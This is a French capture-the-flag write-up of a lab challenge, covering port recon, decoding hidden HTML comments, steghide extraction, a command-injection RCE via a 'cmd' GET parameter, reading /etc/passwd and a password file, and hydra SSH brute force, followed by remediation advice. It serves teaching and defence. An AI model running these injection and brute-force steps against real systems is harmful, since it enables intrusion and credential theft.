# Mefferts #1 — HK Now Store! (user.txt)

- **Catégorie :** cracking (web / stégano / brute force)
- **Difficulté :** medium (1500 pts)
- **Cible :** `10.10.0.6` (Mefferts — CTF Exegol)
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Nmap : services INVERSÉS (HTTP sur 22, SSH sur 80)
  └─> Code source de la page d'accueil  →  2 commentaires HTML cachés
        ├─ /recovery.php (endpoint de récupération de mot de passe)
        └─ base64  →  "backup passwd : 5Uch_4_G3n1u5_cR34ToR"
        └─> /recovery.php : nouveau commentaire empilé base64→base32→hex
              →  "the cubes are the keys to everything" (indice stégano)
              └─> steghide sur cube_gold.jpg (passphrase = backup passwd)
                    →  creds web : uweThePuzzleMaster : i_W4N7_70_C0Ll3C7_4Ll_Pu22l35
                    └─> POST /recovery.php  →  redirection /my_very_secret_dir/index.php
                          └─> RCE via paramètre GET ?cmd=  (www-data)
                                └─> /home/uwe_passwords lisible  →  liste de lignes base64
                                      └─> hydra SSH (port 80) : uwe : FpZGUgw6AgYXZhbmNlci4gQWxvcnMg
                                            └─> ssh uwe  →  cat user.txt  🏁
```

---

## Techniques utilisées

- Reconnaissance réseau (scan de ports/services, détection de services sur ports non standards)
- Énumération web & analyse du code source (commentaires HTML cachés)
- Décodage multi-couches (base64, base32, hex)
- Stéganographie (steghide avec passphrase)
- Analyse de redirection HTTP (fuite via header `Location`)
- Command injection (RCE via paramètre GET)
- Fuite d'information via fichier world-readable
- Brute force d'authentification SSH (hydra)
- Pivot latéral entre comptes (`www-data` → `uwe`)

## Outils utilisés

`nmap`, `curl`, `base64`, `base32`, `xxd`, `exiftool`, `strings`, `steghide`, `hydra`, `ssh`, `sed`

---

## 1. Reconnaissance — scan Nmap

```bash
nmap -sC -sV 10.10.0.6
```

```
PORT   STATE SERVICE VERSION
22/tcp open  http    Apache httpd 2.4.68 ((Debian))
|_http-title: HK Now Store!
|_http-server-header: Apache/2.4.68 (Debian)
80/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Analyse :** point crucial — **les services sont inversés sur les ports**. Le serveur **HTTP (Apache)** écoute sur le **port 22** (habituellement SSH), et le **SSH (OpenSSH)** écoute sur le **port 80** (habituellement HTTP). Nmap ne se fie pas au numéro de port mais bien à la bannière réelle du service (`-sV`), ce qui permet de détecter l'inversion. Toute la suite doit tenir compte de ça : le web se browse sur `:22`, et on se connectera en SSH sur `:80`.

> Leçon : ne jamais présumer du service à partir du numéro de port. Toujours lire la colonne VERSION de nmap.

---

## 2. Énumération web — commentaires cachés dans le code source

Firefox bloque nativement le port 22 (« This address is restricted »). Deux contournements : soit utiliser `curl`, soit ajouter `22` dans `about:config` → `network.security.ports.banned.override`. On travaille en `curl`.

```bash
curl -s -i http://10.10.0.6:22/ | head -50
```

```html
<title>HK Now Store!</title>
...
<p>The website is currently on hold for now, don't hesitate to come back soon for great puzzles!</p>
<!--Note to self - Recover your password at /recovery.php! -->
<!-- VGhlIGJhY2t1cCBwYXNzd2QgaXMgaGVyZSwgdXNlIGl0IGluIGxhc3QgcmVzb3J0LCBpbiBjYXNlIHlvdSBuZWVkIGEga2V5IG9yIHNvbWV0aGluZzogNVVjaF80X0czbjF1NV9jUjM0VG9S -->
```

**Technique :** énumération web par lecture du **code source HTML**. Le thème du site (Rubik's cube / twisty puzzles) et le nom du challenge (**Mefferts**, marque de casse-têtes fondée par **Uwe Meffert**) sont des indices. `curl -i` affiche aussi les en-têtes HTTP. Deux commentaires cachés sont exposés :

1. L'existence d'un endpoint `/recovery.php`.
2. Un blob en **base64**.

### 2.1 Décodage du premier blob (base64)

```bash
echo "VGhlIGJhY2t1cCBwYXNzd2QgaXMgaGVyZSwgdXNlIGl0IGluIGxhc3QgcmVzb3J0LCBpbiBjYXNlIHlvdSBuZWVkIGEga2V5IG9yIHNvbWV0aGluZzogNVVjaF80X0czbjF1NV9jUjM0VG9S" | base64 -d; echo
```

```
The backup passwd is here, use it in last resort, in case you need a key or something: 5Uch_4_G3n1u5_cR34ToR
```

**Explication :** on récupère un **mot de passe de secours** : `5Uch_4_G3n1u5_cR34ToR`. À ce stade on ne sait pas encore à quoi il sert — il servira plus tard de **passphrase steghide**. On le met de côté.

**Identifiants / accès obtenus :** backup passwd = `5Uch_4_G3n1u5_cR34ToR`

---

## 3. /recovery.php — nouveau blob multi-couches

```bash
curl -s -i "http://10.10.0.6:22/recovery.php"
```

```html
<h1>Hello Uwe! I know that you are me, so I know you forgot your password again!</h1>
<form action="/recovery.php" method="POST">
    <input name="user" type="text">
    <input name="pass" type="password">
    <input type="submit" value="Submit">
</form>
<!-- R1U0VE1aUlhHVVpEQU5SV0daVERPTVJXRzQzR01OWlVHSVlETU1KV0c0M0RDTlJaR1pTVEVNQldHUTNEU05SVUdaU1RPTkJTR0EzVFNOVEdHNDJUR1pSU0dBM1RFTlJWR1pTRE1OSldNUTNERU5SVkc0WkRHWUpTR0EzVElOUllHWTJURU1CV0dNM1RLTlJTR1kyVE9NWlNHQTNEQ05aU0dZMlRFTUJYR1EzRFFOUlZHSVlETVlSV0dVM1RTTlpUR0lZRE9OQldNWVpEQU5SVkc0M0RNTkpYR0kzVFNOWlVHWTRETU9KV01VM0RPQ1E9 -->
```

**Analyse :** le formulaire attend un `user` et un `pass` (indice fort : le username est **Uwe**). Un nouveau commentaire caché contient un blob **empilé sur 3 couches d'encodage** :

- couche 1 : **base64** → produit une chaîne tout en MAJUSCULES + chiffres = signature du **base32**
- couche 2 : **base32** → produit une chaîne hexadécimale
- couche 3 : **hex** → texte final

```bash
echo "R1U0VE1aUlhHVVpEQU5SV0daVERPTVJXRzQzR01OWlVHSVlETU1KV0c0M0RDTlJaR1pTVEVNQldHUTNEU05SVUdaU1RPTkJTR0EzVFNOVEdHNDJUR1pSU0dBM1RFTlJWR1pTRE1OSldNUTNERU5SVkc0WkRHWUpTR0EzVElOUllHWTJURU1CV0dNM1RLTlJTR1kyVE9NWlNHQTNEQ05aU0dZMlRFTUJYR1EzRFFOUlZHSVlETVlSV0dVM1RTTlpUR0lZRE9OQldNWVpEQU5SVkc0M0RNTkpYR0kzVFNOWlVHWTRETU9KV01VM0RPQ1E9" | base64 -d | base32 -d | xxd -r -p; echo
```

```
You forgot again didnt you? remember: the cubes are the keys to everything
```

**Explication :** `xxd -r -p` convertit une chaîne hex (`-p` = plain hexdump, `-r` = reverse/décodage) en octets bruts. Le message est un **indice de stéganographie** : « the cubes are the keys to everything » désigne les **5 images de cubes** affichées sur la page d'accueil. Astuce alternative : la recette **Magic** de CyberChef détecte et déroule automatiquement ce genre de couches.

---

## 4. Stéganographie sur les images de cubes

La page d'accueil référence 5 images : `cube_barrel.jpg`, `cube_ghost.jpg`, `cube_gold.jpg`, `cube_max.jpg`, `cube_void.jpg`. On les télécharge toutes.

```bash
mkdir -p ~/mefferts && cd ~/mefferts
for c in barrel ghost gold max void; do
  curl -s -o cube_$c.jpg "http://10.10.0.6:22/assets/cube_$c.jpg"
done
```

Reconnaissance rapide (métadonnées + chaînes) :

```bash
for f in *.jpg; do echo "=== $f ==="; exiftool "$f" | grep -iE "comment|author|user|pass"; done
for f in *.jpg; do echo "=== $f ==="; strings "$f" | grep -iE "pass|user|uwe|key|flag"; done
```

`cube_ghost.jpg` renvoie une trace `?Uwe` (bruit / fausse piste). Le vrai contenu est protégé par **steghide**. On teste chaque image avec la **passphrase = backup passwd** trouvé à l'étape 2 :

```bash
cd ~/mefferts
for f in *.jpg; do
  echo "=== $f ==="
  steghide extract -sf "$f" -p "5Uch_4_G3n1u5_cR34ToR" -xf out_$f.txt 2>&1
done
```

```
=== cube_gold.jpg ===
wrote extracted data to "out_cube_gold.jpg.txt".
```

**Explication :** seul **`cube_gold.jpg`** (« gold » = le bon cube) contient une donnée cachée, déchiffrable avec la passphrase de secours. `steghide extract` : `-sf` = stego file (image porteuse), `-p` = passphrase, `-xf` = fichier de sortie. La stégano JPEG de steghide embarque les données dans les coefficients DCT et les protège par mot de passe symétrique — sans la passphrase, l'extraction échoue.

```bash
cat ~/mefferts/out_cube_gold.jpg.txt
```

```
From me to myself, Uwe, please try to remember your password!

Username: uweThePuzzleMaster
Password: i_W4N7_70_C0Ll3C7_4Ll_Pu22l35
```

**Identifiants / accès obtenus (web) :** `uweThePuzzleMaster : i_W4N7_70_C0Ll3C7_4Ll_Pu22l35`

---

## 5. Authentification sur /recovery.php & fuite via redirection

Ces identifiants sont destinés au **formulaire web** (« Hello Uwe! »), pas au SSH. On les soumet en POST en conservant les cookies de session.

```bash
cd ~/mefferts
curl -s -i -c cookies.txt -b cookies.txt -X POST \
  "http://10.10.0.6:22/recovery.php" \
  --data-urlencode "user=uweThePuzzleMaster" \
  --data-urlencode "pass=i_W4N7_70_C0Ll3C7_4Ll_Pu22l35"
```

```
HTTP/1.1 302 Found
Set-Cookie: login=uwe%3Athisisnotevennecessary; ...
location: /my_very_secret_dir/index.php
Content-Length: 0
```

**Explication :** le login réussi renvoie un **302** dont l'en-tête `location` **fuite un répertoire secret** : `/my_very_secret_dir/index.php` — c'est le « secret website » de l'énoncé. Le cookie `login=uwe:thisisnotevennecessary` confirme que le contrôle d'accès est faible (« this is not even necessary »). `--data-urlencode` encode proprement les valeurs POST ; `-c/-b cookies.txt` écrit/relit le cookie jar (session PHP).

---

## 6. RCE via paramètre GET — command injection

```bash
curl -s -b cookies.txt "http://10.10.0.6:22/my_very_secret_dir/index.php"
```

```html
<h1>Secret Page, don't share!</h1>
<p>GET me a cmd and we'll talk!</p>
<pre>          </pre>
```

**Analyse :** le message « **GET** me a **cmd** » indique un paramètre GET nommé `cmd` dont la sortie s'affiche dans le bloc `<pre>`. C'est une **injection de commande (RCE)** : la page passe la valeur de `cmd` à un exécuteur shell côté serveur sans filtrage.

```bash
curl -s -b cookies.txt "http://10.10.0.6:22/my_very_secret_dir/index.php?cmd=id"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

RCE confirmée en tant que `www-data`. On énumère les comptes et les fichiers accessibles :

```bash
curl -s -b cookies.txt -G \
  --data-urlencode "cmd=ls -la /home; echo '---'; grep sh$ /etc/passwd" \
  "http://10.10.0.6:22/my_very_secret_dir/index.php"
```

```
drwx------ 1 uwe  uwe  4096 ... uwe
-rw-r--r-- 1 root root 1629 ... uwe_passwords
---
root:x:0:0:root:/root:/bin/bash
uwe:x:1000:1000::/home/uwe:/bin/bash
```

**Explication :** `-G` force `curl` à envoyer les `--data-urlencode` en **query string GET** (tout en gérant l'encodage des espaces et caractères spéciaux). Le home `/home/uwe` est verrouillé (`drwx------`, donc pas de lecture directe du `user.txt` en tant que `www-data`), mais le fichier **`/home/uwe_passwords` est world-readable** (`-rw-r--r--`).

---

## 7. Extraction de la liste de mots de passe & brute force SSH

```bash
curl -s -b cookies.txt -G \
  --data-urlencode "cmd=cat /home/uwe_passwords" \
  "http://10.10.0.6:22/my_very_secret_dir/index.php"
```

Le fichier contient une cinquantaine de lignes ressemblant à du base64. **Fausse piste (bait) :** concaténées et décodées en base64, ces lignes donnent la célèbre tirade de Jean-Claude Van Damme sur « la vie » — un leurre destiné à faire perdre du temps.

> Leçon : le fichier n'est PAS à décoder. Chaque **ligne brute** est un candidat mot de passe. En cracking, on teste le fichier tel quel comme wordlist.

On sauvegarde les lignes brutes (sans le HTML autour) et on brute-force le **SSH sur le port 80** :

```bash
cd ~/mefferts
# récupérer uniquement le contenu du <pre> dans un fichier wordlist
curl -s -b cookies.txt -G --data-urlencode "cmd=cat /home/uwe_passwords" \
  "http://10.10.0.6:22/my_very_secret_dir/index.php" \
  | sed -n '/<pre>/,/<\/pre>/p' | sed '1d;$d' | sed 's/^[[:space:]]*//' > uwe_passwords.txt

hydra -l uwe -P uwe_passwords.txt ssh://10.10.0.6 -s 80 -t 4 -V -f
```

```
[80][ssh] host: 10.10.0.6   login: uwe   password: FpZGUgw6AgYXZhbmNlci4gQWxvcnMg
1 of 1 target successfully completed, 1 valid password found
```

**Explication :** `hydra` — `-l uwe` (login fixe), `-P` (liste de mots de passe), `ssh://10.10.0.6 -s 80` (protocole SSH sur le **port 80** à cause de l'inversion), `-t 4` (4 threads, SSH n'aime pas trop de parallélisme), `-V` (verbeux), `-f` (stoppe dès qu'une paire valide est trouvée). Le mot de passe de `uwe` est **une des lignes brutes** : `FpZGUgw6AgYXZhbmNlci4gQWxvcnMg`.

**Identifiants / accès obtenus (SSH) :** `uwe : FpZGUgw6AgYXZhbmNlci4gQWxvcnMg`

---

## 8. Récupération du flag user.txt

```bash
ssh uwe@10.10.0.6 -p 80
# mot de passe : FpZGUgw6AgYXZhbmNlci4gQWxvcnMg
cat user.txt
```

```
EPI{********}
```

🏁 **Challenge validé (user.txt).**

---

## Remédiations (bonnes pratiques défensives)

- **Ports de services inversés / non standards** : ne pas compter sur l'obscurité (security through obscurity). Aligner les services sur leurs ports standards et durcir leur configuration réelle.
- **Secrets dans le code source HTML** : ne jamais laisser de commentaires contenant des chemins sensibles (`/recovery.php`), des mots de passe ou des blobs encodés. L'encodage (base64/base32/hex) **n'est pas du chiffrement**.
- **Stéganographie avec passphrase réutilisée** : ne pas stocker de credentials dans des assets publics ; ne pas réutiliser le même secret (le backup passwd sert aussi de passphrase steghide).
- **Contrôle d'accès faible** : la page « secrète » n'est protégée que par un cookie trivial (`login=uwe:thisisnotevennecessary`). Mettre en place une authentification serveur robuste (sessions signées, vérification côté serveur), pas un simple cookie.
- **Command injection (RCE)** : ne jamais passer une entrée utilisateur à un interpréteur shell (`system`, `exec`, backticks…). Valider/échapper les entrées, préférer des API dédiées, appliquer le principe du moindre privilège.
- **Fichier de secrets world-readable** : `/home/uwe_passwords` ne devrait pas être lisible par `www-data`. Restreindre les permissions (`chmod 600`, propriétaire adéquat) et ne pas stocker de mots de passe en clair sur le disque.
- **Mots de passe faibles / devinables** : `uwe` utilise un mot de passe présent dans une liste accessible. Imposer des mots de passe forts et uniques, activer l'authentification par clé SSH et fail2ban contre le brute force.
